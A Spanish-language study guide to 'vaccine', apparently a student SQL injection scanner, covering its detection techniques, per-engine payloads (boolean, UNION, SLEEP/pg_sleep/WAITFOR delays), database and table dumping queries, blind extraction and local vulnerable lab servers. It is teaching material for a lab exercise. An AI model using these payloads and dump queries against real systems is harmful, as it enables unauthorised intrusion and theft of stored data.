# Vaccine — guía de estudio: cómo funciona por dentro

Lee con `vaccine`, `vaccine_lib/http.py`, `engines.py`, `scanner.py`,
`dumper.py` y los dos labs abiertos.

---

## 1. Panorama

```
./vaccine [-o out.json] [-X GET|POST] URL
   │
   ├─ http.Client          urllib (cabeceras: User-Agent, -H)
   ├─ targets_from         GET: query de la URL · POST: <form> de la página
   ▼
Scanner.scan(target)
   ├─ baseline              petición con los valores originales
   ├─ error                 value + '  → ¿firma de motor en la respuesta?
   ├─ boolean               value + "' AND 1=1-- -" vs "' AND 1=2-- -"
   ├─ union                 UNION SELECT NULL × n → columna visible con UPPER(token)
   └─ time                  SLEEP(2) / pg_sleep(2) / WAITFOR DELAY (según motor)
   ▼
Dumper.dump()
   ├─ databases   (SELECT … information_schema / sqlite_master / pg_database…)
   ├─ tables
   ├─ columns     (information_schema.columns / CREATE TABLE en SQLite)
   └─ data        GROUP_CONCAT / STRING_AGG / LISTAGG de las filas
   ▼
vaccine_data.json  +  informe por pantalla
```

---

## 2. Construir las peticiones (`http.py`)

- `split_url(url)` → `(base_sin_query, [(nombre, valor), …])` con
  `urllib.parse.urlsplit` + `parse_qsl(keep_blank_values=True)`.
- `build_url(base, params)` → `urlencode([tuple(p) for p in params])`.
  Ojo: en Python 3.14 `urlencode` exige que cada elemento sea **tupla**
  (no lista); de ahí la conversión.
- `Client.request(url, method, params)`:
  - GET → `build_url`;
  - POST → cuerpo `application/x-www-form-urlencoded` con `urlencode`.
  - `urllib.request` con `timeout`; `HTTPError` (4xx/5xx) **no** es
    excepción de red: se lee su cuerpo y se devuelve como `Response(status=…)`
    (los errores SQL suelen venir con 500 y queremos leerlos).
  - `elapsed` con `time.monotonic()` → base del time-based.
- `similar(a, b)`: cuerpos normalizando espacios; `SequenceMatcher` ≥ 0.90 →
  «misma página». Separa `1=1` de `1=2`.
- `parse_forms(html, page_url)`: `HTMLParser` que captura `<form action method>`
  y sus `<input name value>` (ignora submit/button/file/reset); `action` se
  resuelve con `urljoin`.

---

## 3. Detección (`scanner.py`)

### 3.1 Error-based

Para cada valor original se prueban `'` y `"`: si la respuesta contiene una
firma (`ERROR_PATTERNS` en `engines.py`) se identifica el motor:

| motor | firmas (ejemplo) |
|---|---|
| MySQL | `You have an error in your SQL syntax`, `1064`, `different number of columns` |
| SQLite | `sqlite3.OperationalError`, `unrecognized token`, `no such column` |
| PostgreSQL | `syntax error at or near`, `PG::SyntaxError`, `ERROR:  syntax error` |
| MSSQL | `Unclosed quotation mark`, `Incorrect syntax near`, `SqlClient` |
| Oracle | `ORA-00933`, `ORA-01756`, `quoted string not properly terminated` |

También sirve para descartar: en el sondeo de UNION, un error de «distinto
número de columnas» indica que ese número no es; cuando el número es correcto
no hay firma de error.

### 3.2 Boolean-based

Se prueban cuatro variantes y nos quedamos con la primera que cumpla
`similar(r_true, baseline) and not similar(r_true, r_false)`:

| contexto | true | false |
|---|---|---|
| string (comentario) | `X' AND 1=1-- -` | `X' AND 1=2-- -` |
| string (sin comentario) | `X' AND '1'='1` | `X' AND '1'='2` |
| numérico (comentario) | `X AND 1=1-- -` | `X AND 1=2-- -` |
| numérico | `X AND 1=1` | `X AND 1=2` |

### 3.3 UNION-based

1. `UNION SELECT NULL` × 1..12: el primer número que **no** produce error del
   motor (ni 5xx) es el número de columnas.
2. Buscar columna visible: en cada posición se pone `UPPER('vax<hex>')` y se
   comprueba que aparece `VAX<HEX>` en la respuesta.
   **Por qué UPPER**: si la página refleja el parámetro, el eco contiene
   `vax<hex>` en minúsculas pero no `VAX<HEX>` → no hay falso positivo.
3. Guardamos `columns`, `visible` y un payload de ejemplo.

### 3.4 Time-based

Con el contexto ya conocido, se añade a la condición:

| motor | expresión |
|---|---|
| MySQL | `AND SLEEP(2)` |
| PostgreSQL | `AND (SELECT 1 FROM pg_sleep(2))=1` |
| MSSQL | `AND 1=1; WAITFOR DELAY '0:0:2'` |

Si `elapsed ≥ 1.5 s` y `elapsed − baseline ≥ 1.0 s` → time-based. Sirve además
para identificar el motor cuando no hay mensaje de error.

---

## 4. El volcado (`dumper.py`)

### 4.1 Extracción por UNION

La columna visible lleva la expresión marcada:

```
MySQL        CONCAT('VAX[', (expr), ']VAX')
SQLite/PG    ('VAX[') || (expr) || (']VAX')
```

`expr` puede ser una **subconsulta escalar**: `(SELECT GROUP_CONCAT(...) …)`.
La respuesta se busca con `re.search(r"VAX\[(.*?)\]VAX", texto, re.S)` y
`html.unescape`. `@@` separa filas, `|` campos.

### 4.2 Las consultas por motor (`SQLDialect`)

| dato | MySQL | SQLite | PostgreSQL | MSSQL | Oracle |
|---|---|---|---|---|---|
| databases | `GROUP_CONCAT(schema_name) FROM information_schema.schemata` | `SELECT 'main'` | `STRING_AGG(datname) FROM pg_database` | `STRING_AGG(name) FROM sys.databases` | `LISTAGG(owner) FROM all_tables` |
| tables | `information_schema.tables WHERE table_schema=DATABASE()` | `sqlite_master WHERE type='table'` | `information_schema.tables WHERE table_schema='public'` | `information_schema.tables` | `all_tables` |
| columns | `CONCAT(table_name,':',column_name)` de `information_schema.columns` | `GROUP_CONCAT(sql) FROM sqlite_master` → se parsea en Python | `table_name||':'||column_name` de `information_schema.columns` | ídem | `all_tab_columns` |
| filas | `CONCAT_WS('|', cols)` dentro de `GROUP_CONCAT(… SEPARATOR '@@')` | `cols || '|' || …` dentro de `GROUP_CONCAT(r, '@@')` | `CONCAT_WS` + `STRING_AGG` | `CONCAT_WS` + `STRING_AGG` | `||` + `LISTAGG` |

### 4.3 SQLite: columnas sin information_schema

`_parse_sqlite_schema(texto)`:

1. cada elemento es una sentencia `CREATE TABLE … ( … )`;
2. nombre de tabla con regex; cuerpo entre el paréntesis de apertura y el
   último `)`;
3. `_split_top_level` parte por comas respetando paréntesis
   (`PRIMARY KEY (a, b)` no se parte);
4. se descartan las partes que empiezan por `PRIMARY`, `UNIQUE`, `FOREIGN`,
   `CHECK`, `CONSTRAINT`, `KEY`; del resto, el primer token (sin `"` `` ` `` `[]`)
   es la columna.

### 4.4 Filas: el detalle del LIMIT

```
SELECT GROUP_CONCAT(r, '@@') FROM (
    SELECT COALESCE(CAST("id" AS TEXT),'') || '|' || … AS r
    FROM "users" LIMIT 100
) AS sub
```

`LIMIT` va **dentro** de la subconsulta: fuera limitaría la salida del
agregado (1 fila), no las filas agregadas. Mismo patrón en MySQL, PG, MSSQL
(`TOP 100`), Oracle (`FETCH FIRST 100 ROWS ONLY`).

### 4.5 Blind (respaldo)

Si no hay UNION reflejado pero sí boolean:

- longitud: `LENGTH((expr)) > mid` con búsqueda binaria;
- cada carácter: `ASCII(SUBSTR((expr), i, 1)) > mid` (SQLite/MSSQL `UNICODE`,
  MySQL/PG `ASCII`);
- el oráculo es la respuesta comparada con `r_true` y `r_false` guardadas.

Es lento (en `tests/lab_test.sh` no se usa porque el lab sí refleja el UNION),
pero cubre el caso «solo boolean/time».

---

## 5. La CLI y el almacén

- `build_parser()` con `argparse`: `-o`, `-X GET|POST`, `-A`, `-H`, `-t`,
  `-v`, `--version`.
- `load_storage(path)`: si no existe crea `{"tool":"vaccine","version":…,"scans":[]}`
  y lo guarda; si existe y está corrupto, empieza vacío sin destruirlo.
- `save_storage(path, data)`: escribe JSON con `indent=2`.
- Cada scan se añade a `scans` (acumula).
- `print_report(record)`: informe legible con técnicas, payloads, bases,
  tablas, columnas y filas.

---

## 6. El laboratorio

- `tests/lab_sqlite.py`: servidor `http.server` con SQLite en memoria; `/` es
  el formulario POST; `/item` (GET y POST) ejecuta
  `SELECT id, name, email FROM users WHERE id = '<id>'`; devuelve 500 con
  `sqlite3.OperationalError: …` si la consulta falla. `/safe` es estática
  (echo del nombre) para el test de no-falso-positivo.
- `tests/lab_mysql.py`: igual pero con `pymysql` contra MariaDB 11; espera a
  la base al arrancar; el error es `MySQL error: (1064, "You have an error in
  your SQL syntax …")`.
- `tests/mysql_init.sql` crea `vulnlab` con `users` y `secrets`.
- `tests/run_checks.sh`: ejecuta los 13 checks dentro del contenedor scanner.

---

## 7. Qué se rompe y cómo se diagnostica

| Síntoma | Causa | Arreglo |
|---|---|---|
| `TypeError: not a valid non-string sequence` | `urlencode` con listas en Python 3.14 | `build_url` convierte a tuplas (ya está) |
| no detecta nada en una página vulnerable | el parámetro no está en la URL: usa `-X POST` o añade `?x=1` | revisa los parámetros |
| boolean falso en página con CSRF/tokens aleatorios | el cuerpo cambia siempre | `similar` se hace tolerante… o prueba en el lab |
| falso positivo de UNION | eco del payload | token en `UPPER` (ya está) |
| falla el dump en MySQL | `GROUP_CONCAT` corta a 1024 por `group_concat_max_len` | sube el límite en el servidor o pagina |
| SQLite no da columnas | el `CREATE TABLE` tiene formato raro | revisa `_parse_sqlite_schema` |
| `vaccine` no crea el JSON | ruta `-o` en directorio inexistente | `save_storage` crea el directorio; mira permisos |
| time-based no salta | SLEEP no se ejecuta (0 filas) o timeout | prueba con un id existente; `-t` suficiente |
